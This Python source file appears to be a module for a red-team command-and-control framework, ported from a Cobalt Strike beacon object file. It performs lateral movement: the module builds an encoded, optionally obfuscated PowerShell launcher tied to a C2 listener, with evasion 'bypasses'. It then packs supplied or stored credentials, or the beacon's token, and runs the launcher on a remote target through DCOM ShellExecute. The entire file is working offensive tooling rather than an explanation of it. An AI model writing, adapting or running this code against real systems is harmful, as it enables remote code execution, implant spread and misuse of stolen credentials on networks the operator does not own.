# Ported from Yaxser/CobaltStrike-BOF
#   https://github.com/Yaxser/CobaltStrike-BOF
#   Pinned SHA 8a2b2f02d245d99306a2e15de9d520ef143883ff

import base64

from simaptic.server.core.db.base import SessionLocal
from simaptic.server.core.exceptions import ModuleValidationException
from simaptic.server.core.module_context import ModuleContext
from simaptic.server.core.module_models import ModuleResult
from simaptic.server.utils.bof_packer import process_arguments

# System PowerShell directory (single trailing backslash). Prefixed onto a
# launcher string that begins with "powershell", matching invoke_wmi. Not a raw
# string: a raw string cannot end in an odd number of backslashes.
POWERSHELL_DIR = "C:\\Windows\\System32\\WindowsPowershell\\v1.0\\"


def _resolve_payload(main_menu, params) -> str | None:
    mode = params.get("Payload", "Empire")
    if mode == "Manual":
        return None
    if mode == "Empire":
        listener = params.get("Listener", "")
        launcher = main_menu.stagergenv2.generate_launcher(
            listener_name=listener,
            language=params.get("Language", "powershell"),
            encode=True,
            obfuscate=str(params.get("Obfuscate", False)).lower() == "true",
            obfuscation_command=params.get("ObfuscateCommand", ""),
            user_agent=params.get("UserAgent", "default"),
            proxy=params.get("Proxy", "default"),
            proxy_creds=params.get("ProxyCreds", "default"),
            bypasses=params.get("Bypasses", ""),
        )
        if not launcher:
            raise ModuleValidationException(f"Invalid listener: {listener}")
        return launcher
    raise ModuleValidationException(f"Unknown Payload mode: {mode}")


def _resolve_credentials(main_menu, params) -> tuple[str, str, str, int]:
    """Map the Credentials toggle to (domain, username, password, is_current).

    The DCOM BOF's convention (BOF-IShellWindows-DCOM.c line 116) is the
    opposite of Yaxser's EventSub BOF: ``isCurrent == 0`` is the branch that
    populates the COAUTHIDENTITY with the supplied creds; non-zero leaves it
    NULL and CoCreateInstanceEx falls back to the current proxy identity
    (the beacon's token). PR 1508's shared ``resolve_credentials`` helper
    standardised on EventSub's convention, which is backwards for DCOM; this
    port uses the DCOM convention directly.

    CurrentToken -> is_current=1 (COAUTHIDENTITY stays NULL, COM uses the
                    beacon's current token).
    Manual       -> is_current=0 (explicit Domain/Username/Password are
                    packed into the COAUTHIDENTITY).
    CredID       -> is_current=0 (credentials pulled from the store are
                    packed into the COAUTHIDENTITY). Empty or unknown CredID
                    yields empty strings (Empire core enforces ``required``
                    at task time, so this only happens in pack-generation
                    tests).
    """
    mode = params.get("Credentials", "CurrentToken")
    if mode == "Manual":
        return (
            params.get("Domain", ""),
            params.get("Username", ""),
            params.get("Password", ""),
            0,
        )
    if mode == "CredID":
        cred_id = params.get("CredID", "")
        if cred_id:
            # Read fields inside the `with` block: a detached ORM instance
            # can raise DetachedInstanceError for lazy attributes once the
            # session closes. The columns here are eager-loaded so they
            # happen to still resolve, but reading them in-scope is the
            # safer idiom.
            with SessionLocal() as db:
                cred = main_menu.credentialsv2.get_by_id(db, cred_id)
                if cred is None:
                    raise ModuleValidationException(f"Invalid CredID: {cred_id}")
                return (
                    cred.domain or "",
                    cred.username or "",
                    cred.password or "",
                    0,
                )
        # cred_id is empty — Empire core's option_util rejects this at task
        # time (CredID is required: true with depends_on == CredID). The
        # fall-through is only reached by the pack-generation CI, which
        # calls generate() with the raw defaults; return the CurrentToken
        # identity so the BOF would run under the beacon's token rather
        # than attempt an authenticated DCOM call with empty creds.
    return "", "", "", 1


class Module:
    @staticmethod
    def generate(context: ModuleContext) -> ModuleResult:
        params = context.params
        main_menu = context.main_menu
        module = context.module

        arch = params.get("Architecture", "x64")
        bof_file = module.bof.x86 if arch == "x86" else module.bof.x64
        bof_data = base64.b64encode(context.read_source_bytes(bof_file)).decode()

        target = params.get("Target", "").strip()

        launcher = _resolve_payload(main_menu, params)
        if launcher is not None:
            # Empire payload: split the PowerShell launcher into executable +
            # args for DCOM ShellExecute. The yaml restricts Language to
            # powershell since a csharp/ironpython launcher blob is not a
            # shell command and DCOM has no way to run one.
            first, _, rest = launcher.partition(" ")
            command = POWERSHELL_DIR + first
            parameters = rest
        else:
            command = params.get("Command", "")
            parameters = params.get("Parameters", "")

        domain, username, password, is_current = _resolve_credentials(main_menu, params)

        # BOF arg order: Target, Domain, Username, Password, Command, Parameters,
        # IsCurrent. format_string 'ZZZZZZi' = 6 wide (UTF-16LE) strings + 1 int.
        hex_data = process_arguments(
            module.bof.format_string,
            [target, domain, username, password, command, parameters, is_current],
        )

        output = main_menu.modulesv2.format_bof_output(
            bof_data_b64=bof_data,
            hex_data=hex_data,
            beacon_language=context.beacon_language,
            obfuscate=context.obfuscate,
            entry_point=module.bof.entry_point or "go",
        )
        if isinstance(output, ModuleResult):
            return output
        return ModuleResult(data=output)
